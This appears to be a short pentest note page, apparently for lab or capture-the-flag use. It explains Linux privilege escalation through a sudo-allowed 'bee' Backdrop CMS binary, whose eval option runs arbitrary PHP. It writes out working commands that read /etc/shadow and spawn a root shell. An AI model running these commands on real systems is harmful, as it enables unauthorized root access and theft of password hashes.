---
icon: terminal
---

# Sudo (bee Binary) - Linux Privilege Escalation

### **Privilege Escalation with the Bee Binary**

We check the sudo privileges:

```bash
sudo -l
```

We can run **/usr/local/bin/bee** as root.

<figure><img src="../../.gitbook/assets/image (645).png" alt=""><figcaption></figcaption></figure>

**Analyse de Bee**

{% hint style="info" %}
Bee is an administration tool for **Backdrop CMS**, similar to **Drush** for Drupal. It allows the execution of various commands.
{% endhint %}

`Usage: bee [global-options] [options] [arguments]`

<figure><img src="../../.gitbook/assets/image (646).png" alt=""><figcaption></figcaption></figure>

We identify the **eval** option, which allows execution of arbitrary PHP code.

<figure><img src="../../.gitbook/assets/image (647).png" alt=""><figcaption></figcaption></figure>

**Read /etc/shadow**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'echo shell_exec("cat /etc/shadow 2>&1");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (649).png" alt=""><figcaption></figcaption></figure>

**Obtention d'un shell root**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'shell_exec("/bin/bash -p");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (650).png" alt=""><figcaption></figcaption></figure>
